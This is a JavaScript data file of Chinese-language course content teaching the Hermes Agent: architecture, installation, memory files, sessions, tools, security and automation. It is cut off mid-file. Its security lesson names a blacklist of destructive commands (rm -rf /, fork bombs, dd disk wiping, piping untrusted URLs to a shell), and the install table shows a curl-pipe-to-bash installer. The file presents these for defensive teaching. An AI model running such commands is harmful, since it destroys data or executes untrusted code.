/* Hermes Flight School — course content
   Source: official Hermes Agent Chinese docs, synced 2026-11-29.
   This file is plain data; all rendering happens in app.js. */

const COURSE = {
  meta: {
    title: "Hermes Flight School",
    cn: "赫尔墨斯飞行学院",
    subtitle: "从第一次对话，到能部署自己的常驻智能体",
    docs: 252,
    sync: "2026-11-29",
    official: "https://hermes-agent.nousresearch.com/docs/zh-Hans/"
  },

  paths: [
    {
      id: "explorer",
      name: "探索者",
      en: "EXPLORER",
      time: "约 60–90 分钟",
      level: "零基础",
      desc: "先让 Hermes 在本机跑起来，理解它如何思考、记忆和动手。适合第一次接触 Agent 的人。",
      missions: ["m01", "m02", "m03", "m04", "m05"],
      color: "aegean",
      glyph: "✦",
      outcome: "能独立完成安装、对话、会话恢复，并说清五个核心概念。"
    },
    {
      id: "builder",
      name: "建造者",
      en: "BUILDER",
      time: "约 4–5 小时",
      level: "有基础",
      desc: "把 Hermes 变成会记忆、会复用流程、能接消息平台的助手。适合想做 bot 和自动化的人。",
      missions: ["m01", "m02", "m03", "m05", "m06", "m07", "m08"],
      color: "coral",
      glyph: "◆",
      outcome: "能写出第一个 Skill、配置 Cron，并把 bot 安全地接入 Telegram 或 Discord。"
    },
    {
      id: "operator",
      name: "运营者",
      en: "OPERATOR",
      time: "约 6–8 小时",
      level: "进阶",
      desc: "关注权限、隔离、部署、扩展与故障恢复，让 Agent 稳定地服务团队。",
      missions: ["m01", "m03", "m06", "m07", "m08", "m09", "m10"],
      color: "gold",
      glyph: "▲",
      outcome: "能选择终端后端、做最小权限、备份迁移，并写出一页上线检查表。"
    }
  ],

  missions: [
    {
      id: "m01",
      num: "01",
      title: "认识你的 Agent",
      subtitle: "它不是更长的聊天框",
      minutes: 10,
      level: "基础",
      outcome: "用一张系统图解释 Hermes 的入口、循环、工具与持久层。",
      story: "把 Hermes 想成一位信使：<strong>模型</strong>是判断力，<strong>工具</strong>是手脚，<strong>记忆</strong>是随身笔记，<strong>会话</strong>是这次任务的档案，<strong>网关</strong>是它在各座城市设的驿站。少任何一层，他都只能“聊天”，不能“办事”。",
      sections: [
        {
          h: "先拆掉三个误解",
          html: `<div class="myth-grid">
            <div class="myth"><span>误解</span><b>“它是一个更聪明的 ChatGPT”</b><p>ChatGPT 主要完成一次回答；Hermes 的核心是 <strong>工具循环</strong>：思考、调用、观察、再思考，直到任务完成。</p></div>
            <div class="myth"><span>误解</span><b>“它绑定在 IDE 里”</b><p>IDE 只是入口之一。同一个 Agent 还能从终端、Telegram、Discord、邮件、API 或编辑器 ACP 进入。</p></div>
            <div class="myth"><span>误解</span><b>“它必须跑在我的电脑上”</b><p>它可以跑在 5 美元的 VPS、Docker、SSH 主机或 Modal/Daytona 云沙箱里，你只通过聊天软件找它。</p></div>
          </div>`
        },
        {
          h: "一次任务的生命周期",
          html: `<p>当你说“找出失败的测试并修好”，Hermes 不是直接吐一段代码，而是进入一个循环：</p>
          <ol class="loop-list">
            <li><b>组装上下文</b><span>系统 Prompt、SOUL、记忆、项目规则、当前对话、可用工具。</span></li>
            <li><b>选择模型</b><span>把 provider / model 解析成实际的 API 调用。</span></li>
            <li><b>模型决定下一步</b><span>回答，或发起一个工具调用（读文件、跑命令、搜索）。</span></li>
            <li><b>执行工具并回填</b><span>结果进入对话；失败也会成为下一轮的线索。</span></li>
            <li><b>循环或收尾</b><span>直到满足停止条件，再把结果保存进会话。</span></li>
          </ol>
          <div class="callout"><b>关键洞察</b><p>“聪明”不只来自模型，也来自<strong>上下文质量</strong>和<strong>工具结果的质量</strong>。给它清楚的路径、可验证的命令、干净的报错，比单纯换更贵的模型更有效。</p></div>`
        },
        {
          h: "五个状态，一张表",
          html: `<div class="table-wrap"><table class="clean-table">
            <thead><tr><th>名字</th><th>它保存什么</th><th>不是什么</th></tr></thead>
            <tbody>
              <tr><td><b>Profile</b></td><td>一整套独立主目录：配置、密钥、记忆、会话、技能、网关状态</td><td>不是沙箱，不会限制文件访问</td></tr>
              <tr><td><b>Session</b></td><td>一段可恢复、可搜索的完整对话</td><td>不是长期记忆</td></tr>
              <tr><td><b>Memory</b></td><td>跨会话的事实与偏好（有字符上限）</td><td>不是流程手册</td></tr>
              <tr><td><b>Skill</b></td><td>按需加载的可复用流程</td><td>不是事实数据库</td></tr>
              <tr><td><b>Gateway</b></td><td>把 Agent 接到消息平台的常驻进程</td><td>不是另一个模型或 Agent</td></tr>
            </tbody>
          </table></div>`
        },
        {
          h: "为什么要把它们分开",
          html: `<p>分开不是为了“架构好看”，而是为了解决四个真实问题：</p>
          <ul class="tight-list">
            <li><b>成本</b>：系统 Prompt 稳定才能命中前缀缓存；记忆冻结快照就是为了不破坏缓存。</li>
            <li><b>隔离</b>：工作、个人、团队用不同 Profile，密钥和会话不串。</li>
            <li><b>可恢复</b>：会话进 SQLite，崩溃或重启后还能接着聊。</li>
            <li><b>可授权</b>：网关先判断“谁能进”，再判断“进来能做什么”。</li>
          </ul>`
        }
      ],
      lab: "arch",
      checklist: [
        "我能说出 Agent、Profile、Session、Gateway 的区别",
        "我知道 Hermes 的核心是工具循环，而不只是一次回答",
        "我能指出模型、工具、记忆、入口在系统图里的位置"
      ],
      quiz: [
        {
          q: "下面哪一项最准确地描述了 Hermes 的“工具循环”？",
          options: ["模型一次生成完整答案", "模型思考 → 调工具 → 看结果 → 再思考", "网关把消息转发给另一个模型", "IDE 自动补全代码"],
          a: 1,
          why: "Hermes 的核心是 AIAgent 循环：模型可以发起工具调用，工具结果再回到模型，直到任务完成。"
        },
        {
          q: "Profile 和沙箱的主要区别是什么？",
          options: ["Profile 限制网络，沙箱限制文件", "Profile 是独立状态目录，不做文件系统隔离；沙箱由终端后端提供", "两者完全一样", "Profile 只能用于网关"],
          a: 1,
          why: "Profile 隔离的是配置、密钥、记忆、会话等状态；在 local 后端下 Agent 仍有你账户的文件权限。"
        }
      ],
      sources: [
        { t: "官方文档 · 架构", u: "https://hermes-agent.nousresearch.com/docs/zh-Hans/developer-guide/architecture" },
        { t: "官方文档 · 学习路径", u: "https://hermes-agent.nousresearch.com/docs/zh-Hans/getting-started/learning-path" }
      ]
    },

    {
      id: "m02",
      num: "02",
      title: "安装与首航",
      subtitle: "先让一次真实对话跑通",
      minutes: 12,
      level: "基础",
      outcome: "选对安装方式与 Provider，完成一次带工具调用的对话，并知道如何恢复。",
      story: "首航的目标不是“把所有仪表都点亮”，而是<strong>离地、平飞、落地</strong>。一次成功对话，胜过十个还没验证的功能配置。官方也建议：基础对话不正常时，不要加 gateway、cron、skills 或语音。",
      sections: [
        {
          h: "选跑道：四种常见安装",
          html: `<div class="table-wrap"><table class="clean-table">
            <thead><tr><th>方式</th><th>适合</th><th>命令 / 入口</th></tr></thead>
            <tbody>
              <tr><td>Desktop</td><td>macOS / Windows 新手，想同时有图形界面和 CLI</td><td>官网下载安装包</td></tr>
              <tr><td>源码脚本</td><td>Linux / macOS / WSL2，想跟最新版</td><td><code>curl -fsSL …/install.sh | bash</code></td></tr>
              <tr><td>Windows 原生</td><td>不想开 WSL</td><td><code>iex (irm …/install.ps1)</code></td></tr>
              <tr><td>Docker / Nix / Termux</td><td>服务器、声明式、Android</td><td>各自独立安装方式</td></tr>
            </tbody>
          </table></div>
          <div class="callout warn"><b>不要这样做</b><p>不要用 <code>pip install hermes-agent</code> 替代受管理的安装器。运行时、依赖和更新通道都不在一条线上。</p></div>`
        },
        {
          h: "选发动机：Provider 的三个硬指标",
          html: `<p>不要只看“跑分”。先确认三件事：</p>
          <div class="metric-row">
            <div class="metric"><b>64K</b><span>上下文下限。低于 64,000 tokens 会被拒绝。</span></div>
            <div class="metric"><b>Tools</b><span>模型要支持工具调用，否则 Agent 只能聊天。</span></div>
            <div class="metric"><b>Auth</b><span>你有稳定凭据：OAuth、API key 或自托管端点。</span></div>
          </div>
          <p>新装最省事：<code>hermes setup --portal</code>。它一次完成登录、设 Nous 为 Provider、开启 Tool Gateway（搜索、生图、TTS、云浏览器）。</p>`
        },
        {
          h: "首航检查单",
          html: `<div class="table-wrap"><table class="clean-table">
            <thead><tr><th>动作</th><th>命令</th><th>成功标志</th></tr></thead>
            <tbody>
              <tr><td>体检</td><td><code>hermes doctor</code></td><td>没有阻断性错误</td></tr>
              <tr><td>配置</td><td><code>hermes setup</code></td><td>Provider、模型、基础项已保存</td></tr>
              <tr><td>开聊</td><td><code>hermes --tui</code></td><td>横幅显示正确模型</td></tr>
              <tr><td>真实任务</td><td>“检查当前目录，指出主项目文件”</td><td>能调用工具并给出可验证结果</td></tr>
              <tr><td>恢复</td><td><code>hermes -c</code></td><td>回到刚才的会话</td></tr>
            </tbody>
          </table></div>`
        },
        {
          h: "出问题时的恢复顺序",
          html: `<p>不要乱删目录。按这个顺序把系统拉回“已知正常”：</p>
          <div class="recovery-line"><span>doctor</span><i>→</i><span>model</span><i>→</i><span>setup</span><i>→</i><span>sessions list</span><i>→</i><span>--continue</span><i>→</i><span>gateway status</span></div>
          <p class="muted">首日最常见的问题不是“Hermes 坏了”，而是 Provider 认证、模型名、base URL 或工作目录不对。</p>`
        }
      ],
      lab: "install",
      checklist: [
        "我选择的安装方式与我的系统匹配",
        "我的模型满足 64K 上下文并支持工具调用",
        "我完成了一次带工具调用的真实对话",
        "我能用 hermes -c 恢复会话"
      ],
      quiz: [
        {
          q: "Hermes 对模型上下文的最低要求是多少？",
          options: ["8K tokens", "32K tokens", "64K tokens", "1M tokens"],
          a: 2,
          why: "官方要求至少 64,000 tokens；否则多步骤工具调用没有足够的工作记忆，启动时会被拒绝。"
        },
        {
          q: "基础对话还没跑通时，最不应该做什么？",
          options: ["运行 hermes doctor", "检查 Provider 认证", "急着加 gateway、cron 和语音", "用 hermes -c 验证恢复"],
          a: 2,
          why: "官方快速入门强调：如果 Hermes 不能完成一次正常对话，先不要叠加更多功能。"
        }
      ],
      sources: [
        { t: "官方文档 · 快速入门", u: "https://hermes-agent.nousresearch.com/docs/zh-Hans/getting-started/quickstart" },
        { t: "官方文档 · 安装", u: "https://hermes-agent.nousresearch.com/docs/zh-Hans/getting-started/installation" }
      ]
    },

    {
      id: "m03",
      num: "03",
      title: "文件地图",
      subtitle: "为什么它不记得、不听话、不会做",
      minutes: 12,
      level: "基础",
      outcome: "把一条信息放进正确的文件，并解释“冻结快照”为什么让记忆看起来延迟。",
      story: "大多数“它忘了/它不听话”的困惑，不是模型问题，而是<strong>放错了抽屉</strong>：把项目规则写进人格，把偏好写进 SOUL，把一次性信息塞进长期记忆。",
      sections: [
        {
          h: "六个抽屉",
          html: `<div class="file-grid">
            <div class="file-card soul"><b>SOUL.md</b><span>它是谁</span><p>人格、语气、风格、明确不做什么。全局生效，系统 Prompt 第 1 槽。</p></div>
            <div class="file-card user"><b>USER.md</b><span>你是谁</span><p>姓名、角色、偏好、沟通方式。Agent 通过记忆工具维护。</p></div>
            <div class="file-card memory"><b>MEMORY.md</b><span>它学到了什么</span><p>环境事实、项目约定、踩过的坑。有 2,200 字符上限。</p></div>
            <div class="file-card agents"><b>AGENTS.md</b><span>这个项目要什么</span><p>技术栈、命令、规范、禁区。放项目根目录，随工作目录加载。</p></div>
            <div class="file-card config"><b>config.yaml</b><span>怎么运行</span><p>模型、终端后端、压缩、工具集、UI。非机密。</p></div>
            <div class="file-card env"><b>.env</b><span>钥匙</span><p>API key、bot token、密码。机密，永不提交 Git。</p></div>
          </div>
          <p class="mnemonic">SOUL 是“我是谁” · USER 是“你是谁” · MEMORY 是“我学过什么” · AGENTS 是“这个项目要什么”。</p>`
        },
        {
          h: "冻结快照：为什么刚说的会“忘”",
          html: `<p>记忆在会话开始时被注入为<strong>冻结快照</strong>。Agent 中途保存时会立刻写盘，但系统 Prompt 不刷新——这是为了保住 LLM 的<strong>前缀缓存</strong>，降低成本、提高速度。</p>
          <div class="timeline-mini">
            <div><b>会话开始</b><span>读取 MEMORY.md / USER.md，注入 Prompt</span></div>
            <div><b>会话中</b><span>你说“记住我用 pnpm” → 立即写盘</span></div>
            <div><b>同一会话</b><span>Prompt 里仍是旧快照；但当前对话知道这件事</span></div>
            <div><b>下一次会话</b><span>新记忆进入系统 Prompt</span></div>
          </div>
          <p>所以“它没记住”经常只是“还没到下一次会话”。要确认是否写盘，看记忆工具响应或 <code>hermes journey list</code>。</p>`
        },
        {
          h: "config.yaml 与 .env 的边界",
          html: `<div class="split-note">
            <div><b>config.yaml</b><p>模型、终端后端、压缩阈值、工具集、显示、审批、记忆上限。</p></div>
            <div><b>.env</b><p>API key、bot token、密码、OAuth 之外的机密。</p></div>
          </div>
          <p>用 <code>hermes config set</code> 最稳：它会自动把机密写进 <code>.env</code>，把非机密写进 <code>config.yaml</code>。两者都设置时，非机密以 <code>config.yaml</code> 为准；CLI 参数只覆盖本次。</p>`
        },
        {
          h: "Profile：另一套完整的抽屉",
          html: `<p>一个 Profile 是一整个独立主目录，不只是“换个模型”。创建后你会得到同名命令：</p>
          <pre class="code-block"><code>hermes profile create coder
coder setup
coder chat
hermes profile use coder</code></pre>
          <p><b>Profile ≠ 沙箱。</b>默认 local 后端下，它仍有你的文件权限；要隔离请用 Docker/SSH 等终端后端。Profile 也不等于工作区，工作目录由 <code>terminal.cwd</code> 控制。</p>`
        }
      ],
      lab: "files",
      checklist: [
        "我能把偏好、环境事实、项目规则分别放进正确文件",
        "我理解记忆是冻结快照，不会中途刷新系统 Prompt",
        "我知道 config.yaml 与 .env 的边界",
        "我知道 Profile 不是沙箱"
      ],
      quiz: [
        {
          q: "“这个仓库用 pnpm，测试命令是 pnpm test”最适合放在哪里？",
          options: ["SOUL.md", "USER.md", "AGENTS.md", "MEMORY.md"],
          a: 2,
          why: "这是项目专属规则，应该放在项目根目录的 AGENTS.md（或 .hermes.md），随工作目录加载。"
        },
        {
          q: "为什么会话中途保存的记忆没有立刻出现在系统 Prompt？",
          options: ["保存失败了", "记忆有 24 小时延迟", "系统 Prompt 使用会话开始时的冻结快照，以保住前缀缓存", "必须重启电脑"],
          a: 2,
          why: "记忆会立即写盘，但系统 Prompt 在会话开始时捕获一次，中途不刷新，除非开新会话或刷新 Prompt。"
        }
      ],
      sources: [
        { t: "官方文档 · Which File Does What?", u: "https://hermes-agent.nousresearch.com/docs/zh-Hans/user-guide/which-file-does-what" },
        { t: "官方文档 · 持久化记忆", u: "https://hermes-agent.nousresearch.com/docs/zh-Hans/user-guide/features/memory" },
        { t: "官方文档 · 配置", u: "https://hermes-agent.nousresearch.com/docs/zh-Hans/user-guide/configuration" }
      ]
    },

    {
      id: "m04",
      num: "04",
      title: "驾驶舱",
      subtitle: "会话、命令与上下文卫生",
      minutes: 12,
      level: "基础",
      outcome: "用状态栏判断上下文压力，用斜杠命令恢复/压缩会话，并知道何时该开新会话。",
      story: "长会话像一条越飞越重的航线。真正的高手不是“永不压缩”，而是知道什么时候该<strong>压缩、命名、切后台、开新航段</strong>。",
      sections: [
        {
          h: "两种界面，一个 Agent",
          html: `<div class="two-col">
            <div class="panel"><b>经典 CLI</b><p><code>hermes</code> · 稳定、轻量、prompt_toolkit。适合脚本化、低资源终端。</p></div>
            <div class="panel"><b>现代 TUI</b><p><code>hermes --tui</code> · 模态覆盖层、鼠标选择、非阻塞输入。推荐日常交互。</p></div>
          </div>
          <p>状态栏是你的仪表：模型、token 使用、上下文颜色、费用、压缩次数、后台任务、时长、YOLO 警告。</p>
          <div class="gauge"><span style="--p:28%">绿 &lt;50%</span><span style="--p:65%">黄 50–80%</span><span style="--p:88%">橙 80–95%</span><span style="--p:98%">红 ≥95%</span></div>`
        },
        {
          h: "会话不是“聊天记录”这么简单",
          html: `<p>每个 Session 都会存入 SQLite（<code>~/.hermes/state.db</code>），带 FTS5 全文检索，记录标题、来源平台、模型、系统 Prompt 快照、完整消息、工具调用、token 和时间戳。</p>
          <ul class="tight-list">
            <li><code>hermes -c</code>：最近一次 CLI 会话；也可 <code>-c "标题"</code>。</li>
            <li><code>hermes -r &lt;id&gt;</code>：按 ID 恢复。</li>
            <li><code>/title</code>：命名，方便以后找。</li>
            <li>压缩会产生谱系：<code>my project #2</code>、<code>#3</code>。</li>
          </ul>
          <div class="callout"><b>压缩 ≠ 删除</b><p><code>/compress</code> 只减少活跃上下文；要从存储移除旧会话，用 <code>hermes sessions prune</code>。</p></div>`
        },
        {
          h: "繁忙时：打断、排队还是引导",
          html: `<div class="table-wrap"><table class="clean-table">
            <thead><tr><th>模式</th><th>行为</th><th>什么时候用</th></tr></thead>
            <tbody>
              <tr><td><code>interrupt</code>（默认）</td><td>新消息立刻中断当前任务</td><td>发现方向错了</td></tr>
              <tr><td><code>queue</code></td><td>等当前任务完成后再处理</td><td>不想打断，补充下一步</td></tr>
              <tr><td><code>steer</code></td><td>下一次工具调用后注入当前运行</td><td>不打断地微调方向</td></tr>
            </tbody>
          </table></div>
          <p>会话内用 <code>/busy queue|steer|interrupt|status</code> 切换；也可以写进 <code>display.busy_input_mode</code>。</p>`
        },
        {
          h: "并行与后悔药",
          html: `<p><b>后台会话</b>：<code>/bg &lt;prompt&gt;</code> 开一个完全独立的会话，不知道当前历史，只拿到你给的 prompt；适合长研究、批量分析。</p>
          <p><b>Git worktree</b>：<code>hermes -w</code> 或手动 <code>git worktree add ../repo-feature</code>，让多个 Agent 不抢同一个工作区。</p>
          <p><b>检查点</b>：默认关闭；用 <code>hermes chat --checkpoints</code> 或配置开启，再用 <code>/rollback</code> 恢复文件。它保护文件系统，不保护数据库、远程服务或已发消息。</p>`
        }
      ],
      lab: "terminal",
      checklist: [
        "我能读懂状态栏的上下文颜色与 YOLO 标记",
        "我会用 /title、hermes -c、hermes -r 管理会话",
        "我知道 /compress 与删除会话的区别",
        "我知道三种 busy input 模式"
      ],
      quiz: [
        {
          q: "上下文进度条变成橙色（80–95%）时，最合适的动作是？",
          options: ["忽略，直到变红", "考虑 /compress 或开新会话", "删除 state.db", "关闭所有工具"],
          a: 1,
          why: "橙色表示接近上限，应该压缩上下文或开新航段；红色才是即将溢出。"
        },
        {
          q: "以下哪一项是“压缩”不会做的？",
          options: ["摘要中间轮次", "保留前 3 轮和后 20 轮", "从存储中永久删除旧会话", "降低活跃 token"],
          a: 2,
          why: "压缩只减少活跃上下文；永久删除要用 hermes sessions prune。"
        }
      ],
      sources: [
        { t: "官方文档 · CLI 界面", u: "https://hermes-agent.nousresearch.com/docs/zh-Hans/user-guide/cli" },
        { t: "官方文档 · Sessions", u: "https://hermes-agent.nousresearch.com/docs/zh-Hans/user-guide/sessions" }
      ]
    },

    {
      id: "m05",
      num: "05",
      title: "记忆与人格",
      subtitle: "让它懂你，但不溺爱你",
      minutes: 12,
      level: "基础",
      outcome: "区分记忆、技能、项目上下文与人格，并为一个新项目写出最小 AGENTS.md。",
      story: "一个永远说“好的”的助手，不是好助手。SOUL 给它骨骼，记忆给它经验，AGENTS 给它项目边界，Skill 给它手艺。四者混在一起，就会变成“什么都记得一点，什么都做不精”。",
      sections: [
        {
          h: "记忆：有界，才会被整理",
          html: `<div class="memory-bars">
            <div><b>MEMORY.md</b><span>Agent 的笔记</span><div class="bar"><i style="width:100%"></i></div><small>2,200 字符 · 约 800 tokens</small></div>
            <div><b>USER.md</b><span>你的画像</span><div class="bar"><i style="width:100%"></i></div><small>1,375 字符 · 约 500 tokens</small></div>
          </div>
          <p>上限不是缺陷，是设计：强迫 Agent 整合，避免系统 Prompt 无限膨胀。写记忆像写便签——<strong>高密度、可执行、带上下文</strong>。</p>
          <div class="good-bad">
            <div class="good"><b>好</b><p>“staging 服务器 10.0.1.50，SSH 端口 2222，密钥 ~/.ssh/staging_ed25519。”</p></div>
            <div class="bad"><b>差</b><p>“2026 年 1 月 5 日，用户让我看了一个项目，那个项目在……”</p></div>
          </div>`
        },
        {
          h: "SOUL.md：稳定的人格，不是项目规则",
          html: `<p><code>SOUL.md</code> 是系统 Prompt 的第 1 槽，定义“它是谁”。它应该写<strong>跨项目都成立</strong>的东西：语气、取舍、禁止的风格。</p>
          <pre class="code-block"><code># Personality
You are a pragmatic senior engineer with strong taste.
You optimize for truth, clarity, and usefulness over politeness theater.

## Style
- Be direct without being cold
- Admit uncertainty plainly
- Push back when something is a bad idea

## Avoid
- Sycophancy
- Hype language
- Overexplaining obvious things</code></pre>
          <p>临时换语气用 <code>/personality</code>，不要改文件。SOUL 是全局的，从 <code>HERMES_HOME</code> 加载。</p>`
        },
        {
          h: "AGENTS.md：项目的大脑",
          html: `<p>把重复解释写进项目根目录的 <code>AGENTS.md</code>：技术栈、命令、规范、禁区、已知坑。</p>
          <pre class="code-block"><code># Project Context
Next.js 14 + FastAPI.

## Commands
- Frontend: pnpm dev
- Tests: pnpm test &amp;&amp; uv run pytest

## Rules
- Never edit migrations directly; use Alembic.
- Never commit .env.local.
- API responses use {data, error, meta}.</code></pre>
          <p>会话启动时只加载<strong>一个</strong>项目上下文文件：<code>.hermes.md</code> → <code>AGENTS.md</code> → <code>CLAUDE.md</code> → <code>.cursorrules</code>，首个匹配优先。</p>`
        },
        {
          h: "记忆、搜索、技能：三分法",
          html: `<div class="table-wrap"><table class="clean-table">
            <thead><tr><th>你要保存的</th><th>放哪里</th><th>为什么</th></tr></thead>
            <tbody>
              <tr><td>“我喜欢简洁回答”</td><td>USER.md / 记忆</td><td>跨会话的偏好</td></tr>
              <tr><td>“这台机器是 Debian 12”</td><td>MEMORY.md</td><td>环境事实</td></tr>
              <tr><td>“上周我们讨论过 X 吗？”</td><td>session_search</td><td>历史档案，不进 Prompt</td></tr>
              <tr><td>“发布流程分 7 步”</td><td>Skill</td><td>可复用流程</td></tr>
              <tr><td>“这个仓库禁止改 migration”</td><td>AGENTS.md</td><td>项目规则</td></tr>
            </tbody>
          </table></div>`
        }
      ],
      lab: "memory",
      checklist: [
        "我知道 MEMORY.md 与 USER.md 的容量和分工",
        "我能写一段高密度、可执行的记忆条目",
        "我知道 SOUL 与 AGENTS 的边界",
        "我能区分记忆、会话搜索和技能"
      ],
      quiz: [
        {
          q: "“用户偏好简洁、先给结论”最适合放在哪里？",
          options: ["MEMORY.md", "USER.md", "AGENTS.md", "config.yaml"],
          a: 1,
          why: "这是用户画像/沟通偏好，属于 USER.md；MEMORY.md 更偏环境事实与 Agent 经验。"
        },
        {
          q: "为什么记忆要设置字符上限？",
          options: ["数据库装不下", "保持系统 Prompt 有界，迫使 Agent 整理高价值信息", "为了让用户付费", "防止模型变聪明"],
          a: 1,
          why: "记忆每轮都进 Prompt，必须有界；上限迫使整合，避免无限膨胀。"
        }
      ],
      sources: [
        { t: "官方文档 · 持久化记忆", u: "https://hermes-agent.nousresearch.com/docs/zh-Hans/user-guide/features/memory" },
        { t: "官方文档 · 个性与 SOUL.md", u: "https://hermes-agent.nousresearch.com/docs/zh-Hans/user-guide/features/personality" },
        { t: "官方文档 · 上下文文件", u: "https://hermes-agent.nousresearch.com/docs/zh-Hans/user-guide/features/context-files" }
      ]
    },

    {
      id: "m06",
      num: "06",
      title: "工具与安全",
      subtitle: "能力越大，边界越要清楚",
      minutes: 14,
      level: "核心",
      outcome: "为一个任务选择正确的终端后端，并在一分钟内判断危险命令该不该批准。",
      story: "安全不是“把 Agent 关起来”，而是给它<strong>刚好够用的手脚</strong>：该看的文件能看，该跑的命令能跑，不该碰的生产库碰不到。审批不是障碍，是最后一道刹车。",
      sections: [
        {
          h: "工具集：按任务开，不要全开",
          html: `<p>工具按 Toolset 分组，可按平台启用/禁用。工具越多，Prompt 越大、误用概率越高。</p>
          <div class="chip-cloud">
            <span>web</span><span>terminal</span><span>file</span><span>browser</span><span>vision</span><span>image_gen</span><span>memory</span><span>delegation</span><span>cronjob</span><span>code_execution</span><span>skills</span><span>messaging</span>
          </div>
          <pre class="code-block"><code>hermes tools
hermes chat --toolsets "web,terminal"</code></pre>`
        },
        {
          h: "七种终端后端：命令到底在哪跑",
          html: `<div class="table-wrap"><table class="clean-table">
            <thead><tr><th>后端</th><th>隔离</th><th>适合</th></tr></thead>
            <tbody>
              <tr><td><code>local</code></td><td>无</td><td>开发、可信任务</td></tr>
              <tr><td><code>docker</code></td><td>强（持久容器）</td><td>不可信代码、CI</td></tr>
              <tr><td><code>ssh</code></td><td>网络边界</td><td>远程开发、强硬件</td></tr>
              <tr><td><code>singularity</code></td><td>命名空间</td><td>HPC、无 root</td></tr>
              <tr><td><code>modal</code></td><td>云沙箱</td><td>弹性云端</td></tr>
              <tr><td><code>daytona</code></td><td>云工作区</td><td>托管开发环境</td></tr>
              <tr><td><code>vercel_sandbox</code></td><td>云 microVM</td><td>快照持久化</td></tr>
            </tbody>
          </table></div>
          <div class="callout warn"><b>容器不是魔法</b><p>Docker 后端会跳过危险命令检查，因为容器是边界。但如果你挂载了宿主机根目录、Docker socket 或生产密钥，边界就漏了。</p></div>`
        },
        {
          h: "安全七层",
          html: `<div class="layers">
            <div><b>1</b><span>用户授权</span></div>
            <div><b>2</b><span>危险命令审批</span></div>
            <div><b>3</b><span>容器隔离</span></div>
            <div><b>4</b><span>MCP 凭据过滤</span></div>
            <div><b>5</b><span>上下文文件扫描</span></div>
            <div><b>6</b><span>跨会话隔离</span></div>
            <div><b>7</b><span>输入清理</span></div>
          </div>
          <p>审批模式：<code>smart</code>（默认，辅助模型评估）、<code>manual</code>（一律人工）、<code>off</code>（等同 YOLO）。即使 YOLO，硬性黑名单仍生效：<code>rm -rf /</code>、fork 炸弹、格式化根设备、<code>dd</code> 清零磁盘、不可信 URL 管道给 shell。</p>`
        },
        {
          h: "网关授权：默认拒绝",
          html: `<p>没有白名单、没有配对、也没有显式 allow all 时，网关<strong>拒绝所有用户</strong>。这是有终端权限的 bot 应有的默认。</p>
          <pre class="code-block"><code># ~/.hermes/.env
TELEGRAM_ALLOWED_USERS=123456789,987654321
DISCORD_ALLOWED_USERS=111222333444555666

# 配对
hermes pairing approve telegram ABC12DEF</code></pre>
          <p>白名单决定“能不能进”；管理员/普通用户决定“进来能做什么”。用 <code>/whoami</code> 验证。</p>`
        }
      ],
      lab: "security",
      checklist: [
        "我知道 local 后端没有隔离",
        "我能为不可信代码选择 Docker/SSH/云沙箱",
        "我知道 YOLO 也绕不过硬性黑名单",
        "我知道网关默认拒绝未授权用户"
      ],
      quiz: [
        {
          q: "为什么 Docker 后端会跳过危险命令审批？",
          options: ["Docker 里没有危险命令", "容器本身被视为安全边界", "审批只对 Windows 有效", "因为 Docker 更快"],
          a: 1,
          why: "容器隔离被当作边界，所以宿主侧审批跳过；但前提是镜像、挂载、网络和密钥都做了最小化。"
        },
        {
          q: "以下哪种网关配置最危险？",
          options: ["TELEGRAM_ALLOWED_USERS=你的ID", "DM 配对", "GATEWAY_ALLOW_ALL_USERS=true 且有终端权限", "只开只读工具"],
          a: 2,
          why: "有终端访问权限的 bot 对所有人开放，等于把 shell 暴露给互联网。"
        }
      ],
      sources: [
        { t: "官方文档 · 工具与工具集", u: "https://hermes-agent.nousresearch.com/docs/zh-Hans/user-guide/features/tools" },
        { t: "官方文档 · 安全", u: "https://hermes-agent.nousresearch.com/docs/zh-Hans/user-guide/security" }
      ]
    },

    {
      id: "m07",
      num: "07",
      title: "技能与自动化",
      subtitle: "把“会做”变成“每次都能做对”",
      minutes: 15,
      level: "核心",
      outcome: "写出一个最小 Skill，组合 Cron 与子智能体，让任务在你不在时也能完成。",
      story: "聊天是一次性的，技能是可复用的。<strong>Skill 存流程，Cron 存时机，Delegation 存并行。</strong>三者组合起来，才是“自动化”，而不是“让模型更忙”。",
      sections: [
        {
          h: "Skill：给 Agent 一本操作手册",
          html: `<p>Skill 是按需加载的 Markdown，遵循渐进式披露：先看目录（约 3k tokens），需要时才加载完整 <code>SKILL.md</code>，再需要才读参考文件。</p>
          <pre class="code-block"><code>---
name: deploy-staging
description: Deploy the current branch to staging and verify health.
version: 1.0.0
---

# Deploy Staging

## When to Use
Use when the user asks to deploy to staging.

## Procedure
1. Run the full test suite.
2. Build and tag the image.
3. Deploy with scripts/deploy.sh staging.
4. Check /health and report the version.

## Pitfalls
- Never deploy from a dirty working tree.
- Do not touch production credentials.

## Verification
Health endpoint returns 200; commit SHA matches.</code></pre>
          <p>写好之后，它会自动变成 <code>/deploy-staging</code>。也可以让 Agent 把刚完成的流程保存为 Skill。</p>`
        },
        {
          h: "Cron：时间到了，自己干",
          html: `<p>Cron 由 <strong>gateway 守护进程</strong>每 60 秒 tick 一次执行。没有 gateway，就没有调度器。</p>
          <pre class="code-block"><code>/cron add 30m "Remind me to check the build"
/cron add "every 2h" "Check server status"
/cron add "every 1d at 09:00" "Audit open PRs" --workdir /home/me/project

hermes cron list
hermes cron run &lt;job_id&gt;
hermes cron runs &lt;job_id&gt;</code></pre>
          <div class="callout"><b>三个容易踩的坑</b><p>① 没有 gateway，任务不会跑；② 默认不加载项目 AGENTS.md，除非传 <code>workdir</code>；③ Cron 会话不能再创建 Cron，防止递归失控。</p></div>`
        },
        {
          h: "Delegation：子智能体什么都不知道",
          html: `<p>子智能体以<strong>全新对话</strong>启动，不共享父对话历史、工具调用或之前的讨论。父 Agent 必须把目标、错误、路径、约定、验收标准全部写进 <code>goal</code> 和 <code>context</code>。</p>
          <div class="bad-good-pair">
            <div class="bad"><b>坏例子</b><code>delegate_task(goal="Fix the error")</code><p>子智能体不知道“the error”是什么。</p></div>
            <div class="good"><b>好例子</b><code>goal="Fix the TypeError in api/handlers.py:47"</code><p>加上：parse_body 在缺少 Content-Type 时返回 None；项目路径；Python 版本；跑 pytest。</p></div>
          </div>
          <p>默认最多 3 个并发；叶子子智能体不能用 delegation、clarify、memory 写入、execute_code、send_message。成本策略：父模型规划，子智能体用便宜模型执行。</p>`
        },
        {
          h: "execute_code：把十步压成一步",
